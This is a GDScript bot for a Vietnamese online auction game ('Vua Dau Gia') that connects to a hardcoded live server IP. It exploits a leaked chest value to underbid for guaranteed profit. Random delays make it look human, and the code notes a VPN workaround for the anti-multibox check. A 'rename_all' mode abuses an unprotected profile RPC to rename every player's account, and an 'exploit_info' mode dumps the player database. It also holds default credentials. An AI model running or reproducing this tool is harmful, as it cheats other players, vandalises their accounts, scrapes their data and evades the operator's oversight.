extends Node

const PORT = 11111
const SERVER_IP = "103.67.197.142"
const PHIEN_BAN_GAME = "v1.21"

var peer: ENetMultiplayerPeer
var account: String
var password_hash: String
var nickname: String
var logged_in = false
var in_match = false
var in_queue = false
var my_uid = ""
var my_money = 0
var chest_value = 0
var chest_items = []
var current_vong = 1
var match_players = {}
var da_dat_gia = false
var da_bo_cuoc = false
var bot_mode = "auto_grind"
var target_room = "Vào Nghề"
var match_count = 0
var win_count = 0
var total_profit = 0
var leaderboard_data = {}
var match_start_money = 0
var requeue_timer = 0.0
var match_timeout_timer = 0.0
var waiting_for_result = false

var cac_tran_dang_danh = {}
var nguoi_choi_thuoc_tran = {}
var bo_dem_id_tran = 0
var players_actually_in_battle = []
var connected_players = {}
const FILE_DU_LIEU = "user://ho_so_dai_gia.json"
var du_lieu_may_chu = {}
var lich_su_chat_lobby: Array = []
var ip_nguoi_choi = {}
var thong_bao_dang_cho = {}
var waiting_rooms = {}
var room_wait_times = {}

func _ready():
	account = _get_arg("--account", "binhbumpro")
	var raw_pass = _get_arg("--password", "binhna123")
	password_hash = raw_pass.sha256_text()
	nickname = _get_arg("--nickname", "DũngCTThầmYêuRiku")
	bot_mode = _get_arg("--mode", "auto_grind")
	target_room = _get_arg("--room", "Vào Nghề")

	print("╔══════════════════════════════════════════════╗")
	print("║  VUA DAU GIA - CHEST VALUE EXPLOIT BOT v2.0  ║")
	print("╠══════════════════════════════════════════════╣")
	print("║ Account:  ", account)
	print("║ Mode:     ", bot_mode)
	print("║ Room:     ", target_room)
	print("║ Strategy: Know chest value → bid 70-85%      ║")
	print("║           = guaranteed 15-30% profit/match    ║")
	print("╚══════════════════════════════════════════════╝")

	multiplayer.connected_to_server.connect(_on_connected)
	multiplayer.connection_failed.connect(_on_failed)
	multiplayer.server_disconnected.connect(_on_disconnected)

	_do_connect()

func _get_arg(key: String, default: String) -> String:
	for arg in OS.get_cmdline_args():
		if arg.begins_with(key + "="):
			return arg.split("=", true, 1)[1]
	return default

func _do_connect():
	if peer != null:
		peer.close()
	peer = ENetMultiplayerPeer.new()
	var err = peer.create_client(SERVER_IP, PORT)
	if err != OK:
		print("[BOT] Connect failed, retrying in 5s...")
		await get_tree().create_timer(5.0).timeout
		_do_connect()
		return
	multiplayer.multiplayer_peer = peer
	print("[BOT] Connecting to %s:%d..." % [SERVER_IP, PORT])

func _on_connected():
	print("[BOT] Connected! Peer ID: ", multiplayer.get_unique_id())
	rpc_id(1, "register_player_on_server",
		str(account), str(password_hash), str(nickname),
		int(0), str("login"), str(PHIEN_BAN_GAME)
	)

func _on_failed():
	print("[BOT] Connection failed! Retrying in 5s...")
	logged_in = false
	in_match = false
	in_queue = false
	await get_tree().create_timer(5.0).timeout
	_do_connect()

func _on_disconnected():
	print("[BOT] Disconnected! Reconnecting in 3s...")
	logged_in = false
	in_match = false
	in_queue = false
	await get_tree().create_timer(3.0).timeout
	_do_connect()

# ╔══════════════════════════════════════╗
# ║  EXPLOIT: OPTIMAL BID WITH PERFECT   ║
# ║  INFORMATION (chest value known)      ║
# ╚══════════════════════════════════════╝

func _calculate_optimal_bid() -> int:
	if chest_value <= 0:
		return 500

	# STRATEGY: We KNOW the chest value (server leaked it)
	# Normal players bid BLIND. We bid with perfect information.
	#
	# Early rounds: bid lower (other players still exploring)
	# Late rounds: bid higher to secure win
	# Always bid BELOW chest value = guaranteed profit
	var ratio = 0.0
	match current_vong:
		1: ratio = 0.65  # Vòng 1: aggressive low bid, profit 35%
		2: ratio = 0.72  # Vòng 2: slightly higher
		3: ratio = 0.78  # Vòng 3: competitive
		4: ratio = 0.84  # Vòng 4: must win territory
		_: ratio = 0.88  # Vòng 5: final push, still profitable

	var bid = int(chest_value * ratio)

	if bid > my_money:
		bid = int(my_money * 0.9)

	bid = int(bid / 100) * 100
	if bid <= 0:
		bid = 100

	return bid

func _auto_bid():
	if da_dat_gia or da_bo_cuoc or not in_match:
		return

	var bid = _calculate_optimal_bid()
	var expected_profit = chest_value - bid
	var profit_pct = 0.0
	if chest_value > 0:
		profit_pct = (float(expected_profit) / float(chest_value)) * 100.0

	print("[EXPLOIT] ┌─── BID CALCULATION ───┐")
	print("[EXPLOIT] │ Vòng:           %d" % current_vong)
	print("[EXPLOIT] │ Chest Value:    %s (LEAKED)" % _fmt(chest_value))
	print("[EXPLOIT] │ Our Bid:        %s" % _fmt(bid))
	print("[EXPLOIT] │ Expected Profit: +%s (%.1f%%)" % [_fmt(expected_profit), profit_pct])
	print("[EXPLOIT] │ Our Balance:    %s" % _fmt(my_money))
	print("[EXPLOIT] └───────────────────────┘")

	da_dat_gia = true
	waiting_for_result = true
	rpc_id(1, "nhan_gia_tu_doi_thu_server", bid)

func _auto_queue():
	if in_match or in_queue or not logged_in:
		return

	# Check minimum money for room
	var min_money = 0
	match target_room:
		"Vào Nghề": min_money = 1000
		"Hiểu Biết": min_money = 10000
		"Bậc Thầy": min_money = 50000

	if my_money < min_money:
		# Downgrade room
		if my_money >= 10000:
			target_room = "Hiểu Biết"
		elif my_money >= 1000:
			target_room = "Vào Nghề"
		else:
			print("[BOT] Broke! Only %d left. Cannot play." % my_money)
			return

	print("\n[BOT] ═══ QUEUING: %s (Balance: %s) ═══" % [target_room, _fmt(my_money)])
	in_queue = true
	requeue_timer = 0.0
	rpc_id(1, "dang_ky_tim_tran", target_room)

func _match_ended():
	var profit = my_money - match_start_money
	total_profit += profit
	print("\n[BOT] ╔═══ MATCH #%d ENDED ═══╗" % match_count)
	print("[BOT] ║ Result: %s%s" % ["+" if profit >= 0 else "", _fmt(profit)])
	print("[BOT] ║ Balance: %s" % _fmt(my_money))
	print("[BOT] ║ Total Profit: %s%s" % ["+" if total_profit >= 0 else "", _fmt(total_profit)])
	print("[BOT] ║ Win Rate: %d/%d" % [win_count, match_count])
	print("[BOT] ╚═══════════════════════╝\n")

	# Tell server we're leaving the match
	rpc_id(1, "roi_khoi_tran_dau")

	in_match = false
	in_queue = false
	da_dat_gia = false
	da_bo_cuoc = false
	waiting_for_result = false
	chest_value = 0
	current_vong = 1
	match_timeout_timer = 0.0
	requeue_timer = 0.0

	# Re-queue after short delay
	await get_tree().create_timer(3.0).timeout
	_auto_queue()

func _fmt(n: int) -> String:
	var s = str(abs(n))
	var formatted = ""
	var count = 0
	for i in range(s.length() - 1, -1, -1):
		formatted = s[i] + formatted
		count += 1
		if count == 3 and i > 0:
			formatted = "." + formatted
			count = 0
	return ("-" if n < 0 else "") + formatted

# ╔══════════════════════════════════════╗
# ║  MAIN LOOP                           ║
# ╚══════════════════════════════════════╝

func _process(delta):
	if not logged_in:
		return

	# Auto re-queue when idle
	if not in_match and not in_queue and bot_mode == "auto_grind":
		requeue_timer += delta
		if requeue_timer > 8.0:
			requeue_timer = 0.0
			_auto_queue()

	# Match timeout safety (5 minutes max per match)
	if in_match:
		match_timeout_timer += delta
		if match_timeout_timer > 300.0:
			print("[BOT] Match timeout (5min)! Force ending.")
			_match_ended()

# ╔══════════════════════════════════════╗
# ║  RPC HANDLERS                        ║
# ╚══════════════════════════════════════╝

@rpc("authority", "call_local", "reliable")
func dong_bo_du_lieu_ve_client(uid_goc, tien_goc, ho_so_goc, avatar_goc, ten_goc):
	my_uid = str(uid_goc)
	my_money = int(tien_goc)
	nickname = str(ten_goc)
	print("[BOT] Synced: UID=%s Money=%s Name=%s" % [my_uid, _fmt(my_money), ten_goc])

@rpc("any_peer", "call_remote", "reliable")
func register_player_on_server(p_account: String, p_password: String, p_name: String, p_avatar: int, loai_yeu_cau: String, p_version: String = "v1.21"):
	pass

@rpc("authority", "call_local", "reliable")
func chap_nhan_dang_ky():
	logged_in = true
	print("[BOT] ✓ Logged in successfully!")
	rpc_id(1, "yeu_cau_dong_bo_bxh_tu_database")

	if bot_mode == "rename_all":
		print("[BOT] VULN-009 mode - waiting for leaderboard...")
	elif bot_mode == "auto_grind":
		await get_tree().create_timer(2.0).timeout
		_auto_queue()
	elif bot_mode == "exploit_info":
		print("[BOT] Info mode - dumping leaderboard...")
		await get_tree().create_timer(10.0).timeout
		get_tree().quit(0)

@rpc("authority", "call_local", "reliable")
func thong_bao_trung_ten(noi_dung: String):
	print("[SERVER] ", noi_dung)
	if "Phiên bản" in noi_dung:
		print("[BOT] Version mismatch! Cannot continue.")
		get_tree().quit(1)

@rpc("authority", "call_local", "reliable")
func dong_bo_ho_so_tu_server(ho_so_chuan):
	print("[BOT] Profile synced: matches=%s chests=%s" % [
		str(ho_so_chuan.get("tong_tran_da_choi", 0)),
		str(ho_so_chuan.get("tong_ruong_da_mo", 0))
	])

@rpc("authority", "call_local", "reliable")
func dong_bo_tien_tu_server(tien_chuan):
	my_money = int(tien_chuan)
	print("[BOT] Money synced: %s" % _fmt(my_money))

@rpc("authority", "call_local", "reliable")
func nhan_danh_sach_phong(danh_sach_moi):
	match_players = danh_sach_moi
	print("[BOT] Matched with %d players:" % match_players.size())
	for id in match_players:
		var p = match_players[id]
		print("  → [%d] %s (money: %s)" % [id, p.get("name","?"), _fmt(p.get("money",0))])

@rpc("authority", "call_local", "reliable")
func lenh_vao_tran_dong_loat():
	print("\n[BOT] ████ MATCH STARTED! ████")
	in_match = true
	in_queue = false
	current_vong = 1
	da_dat_gia = false
	da_bo_cuoc = false
	waiting_for_result = false
	match_count += 1
	match_start_money = my_money
	match_timeout_timer = 0.0
	chest_value = 0

	await get_tree().create_timer(1.5).timeout
	rpc_id(1, "yeu_cau_gui_ruong_server")

# === THE EXPLOIT: Server leaks chest value ===
@rpc("authority", "call_local", "reliable")
func client_nhan_ruong(items_data, total_val):
	chest_value = int(total_val)
	chest_items = items_data
	print("")
	print("[EXPLOIT] ████████████████████████████████████████")
	print("[EXPLOIT] ██ CHEST VALUE INTERCEPTED: %s ██" % _fmt(chest_value))
	print("[EXPLOIT] ██ Items in chest: %d                ██" % items_data.size())
	print("[EXPLOIT] ██ Normal players: bid BLIND          ██")
	print("[EXPLOIT] ██ Us (bot):       bid with ANSWERS   ██")
	print("[EXPLOIT] ████████████████████████████████████████")
	print("")

	# Wait for round to start, then auto-bid
	await get_tree().create_timer(3.0).timeout
	if not da_dat_gia and in_match:
		_auto_bid()

@rpc("authority", "call_local", "reliable")
func client_kich_hoat_dong_ho():
	print("[BOT] Round clock started")
	if not da_dat_gia and not da_bo_cuoc and in_match:
		# Delay bid slightly to seem human
		await get_tree().create_timer(randf_range(2.0, 5.0)).timeout
		_auto_bid()

@rpc("authority", "unreliable")
func client_dong_bo_thoi_gian(thoi_gian_moi):
	var t = int(thoi_gian_moi)
	if t <= 8 and not da_dat_gia and not da_bo_cuoc and in_match:
		print("[BOT] Time running low (%ds)! Emergency bid!" % t)
		_auto_bid()

@rpc("authority", "call_local", "reliable")
func client_hien_thi_ket_qua(dict_gia, winner_id):
	var my_id = multiplayer.get_unique_id()
	waiting_for_result = false

	print("[BOT] Round %d results:" % current_vong)
	for id in dict_gia:
		var name = "?"
		if match_players.has(id):
			name = match_players[id].get("name", "?")
		if id == my_id:
			name = nickname + " (US)"
		print("  → [%d] %s bid: %s" % [id, name, _fmt(dict_gia[id])])

	if winner_id == my_id:
		win_count += 1
		var my_bid = dict_gia.get(my_id, 0)
		var profit = chest_value - my_bid
		print("[BOT] ★★★ WE WON! Profit: +%s ★★★" % _fmt(profit))
		# Match will end - wait for server to process
		await get_tree().create_timer(5.0).timeout
		_match_ended()
	elif winner_id > 0 and winner_id != my_id:
		var winner_name = "?"
		if match_players.has(winner_id):
			winner_name = match_players[winner_id].get("name", "?")
		print("[BOT] Lost to %s. Match ending." % winner_name)
		await get_tree().create_timer(5.0).timeout
		_match_ended()
	else:
		print("[BOT] No winner yet → next round")

@rpc("authority", "call_local", "reliable")
func client_chuyen_vong():
	current_vong += 1
	da_dat_gia = false
	waiting_for_result = false
	print("\n[BOT] ─── ROUND %d ───" % current_vong)

	if current_vong > 5:
		print("[BOT] All 5 rounds done. Match ending.")
		await get_tree().create_timer(5.0).timeout
		_match_ended()
		return

	# Auto bid with human-like delay
	await get_tree().create_timer(randf_range(2.0, 4.0)).timeout
	if not da_dat_gia and in_match:
		_auto_bid()

@rpc("authority", "call_local", "reliable")
func cap_nhat_dict_bxh(data_moi: Dictionary):
	leaderboard_data = data_moi
	if bot_mode == "rename_all":
		var rename_target = _get_arg("--rename-to", "DũngCTThầmYêuRiku")
		print("\n[VULN009] === RENAME ALL ACCOUNTS TO: %s ===" % rename_target)
		var targets = []
		for acc in data_moi:
			var p = data_moi[acc]
			var cur_name = p.get("name", "")
			if cur_name != rename_target:
				targets.append(acc)
				print("  [TARGET] %s (%s)" % [acc, cur_name])
			else:
				print("  [SKIP] %s" % acc)
		print("[VULN009] %d accounts to rename\n" % targets.size())
		if targets.size() == 0:
			print("[VULN009] All accounts already renamed!")
			await get_tree().create_timer(2.0).timeout
			get_tree().quit(0)
			return
		for i in range(targets.size()):
			var acc = targets[i]
			print("[VULN009] [%d/%d] %s -> %s" % [i+1, targets.size(), acc, rename_target])
			gui_ho_so_len_server.rpc_id(1, acc, rename_target, 0, 0, 0.0, 0, 0, 0)
			await get_tree().create_timer(0.05).timeout
		print("[VULN009] === DONE === Renamed %d accounts!" % targets.size())
		await get_tree().create_timer(3.0).timeout
		get_tree().quit(0)
	elif bot_mode == "exploit_info":
		print("\n[INTEL] === FULL PLAYER DATABASE DUMP ===")
		var sorted_p = []
		for acc in data_moi:
			var p = data_moi[acc]
			sorted_p.append({
				"account": acc, "name": p.get("name","?"),
				"money": p.get("money",0), "matches": p.get("matches",0),
				"chests": p.get("chests",0), "max_profit": p.get("max_profit",0)
			})
		sorted_p.sort_custom(func(a,b): return a["money"] > b["money"])
		for i in range(sorted_p.size()):
			var p = sorted_p[i]
			print("  #%d | %s (acc:%s) | $%d | %dW/%dM" % [
				i+1, p["name"], p["account"], p["money"], p["chests"], p["matches"]
			])
		print("[INTEL] Total: %d players\n" % sorted_p.size())

@rpc("authority", "call_local", "reliable")
func bi_da_khoi_server(ly_do: String):
	print("[BOT] KICKED: ", ly_do)
	logged_in = false
	in_match = false

@rpc("authority", "call_local", "reliable")
func cap_nhat_con_so_ccu(so_luong: int):
	print("[BOT] Players online: ", so_luong)

@rpc("any_peer", "call_local", "reliable")
func thong_bao_toan_server(msg: String):
	print("[BROADCAST] ", msg)
	if "2 nick chung mạng" in msg:
		print("[BOT] ⚠ Anti-multibox triggered! Need VPN for multi-bot")
		in_queue = false

@rpc("authority", "call_remote", "reliable")
func client_bi_tu_choi_ghep_tran():
	print("[BOT] Match rejected by server")
	in_queue = false
	await get_tree().create_timer(15.0).timeout
	_auto_queue()

@rpc("authority", "call_local", "reliable")
func client_xac_nhan_bo_cuoc(id_nguoi_bo):
	print("[BOT] Player %s forfeited" % str(id_nguoi_bo))

# === Stub RPCs (must exist for checksum match) ===

@rpc("any_peer", "call_remote", "reliable")
func nhan_gia_tu_doi_thu_server(price):
	pass

@rpc("any_peer", "call_remote", "reliable")
func gui_ho_so_len_server(p_acc, p_name, p_avatar, _p_matches, _p_win_rate, _p_chests, _p_max_profit, _p_max_loss):
	pass

@rpc("any_peer", "call_remote", "reliable")
func roi_khoi_tran_dau():
	pass

@rpc("any_peer", "call_remote", "reliable")
func cap_nhat_avatar_tren_server(moi_index: int):
	pass

@rpc("any_peer", "call_remote", "reliable")
func yeu_cau_dong_bo_bxh_tu_database():
	pass

@rpc("any_peer", "call_remote", "reliable")
func dang_ky_tim_tran(ten_phong):
	pass

@rpc("any_peer", "call_remote", "reliable")
func huy_tim_tran_server():
	pass

@rpc("any_peer", "call_remote", "reliable")
func yeu_cau_gui_ruong_server():
	pass

@rpc("any_peer", "call_remote", "reliable")
func gui_ccu_moi_nhat():
	pass

@rpc("any_peer", "call_remote", "reliable")
func gui_tin_nhan_len_server(ten_nguoi_gui: String, noi_dung: String):
	pass

@rpc("any_peer", "call_remote", "reliable")
func xin_lich_su_chat():
	pass

@rpc("any_peer", "call_remote", "reliable")
func xac_nhan_bo_cuoc_server():
	pass

@rpc("any_peer", "call_remote", "reliable")
func kiem_tra_id_dang_ky(p_account: String):
	pass

@rpc("any_peer", "call_remote", "reliable")
func khach_yeu_cau_vinh_danh_sau_tran():
	pass

@rpc("authority", "call_local", "reliable")
func client_nhan_tin_nhan_moi(tin_nhan: Dictionary):
	pass

@rpc("authority", "call_local", "reliable")
func client_nhan_toan_bo_lich_su(mang_lich_su: Array):
	pass

@rpc("authority", "call_remote", "reliable")
func yeu_cau_dat_ten_moi():
	pass
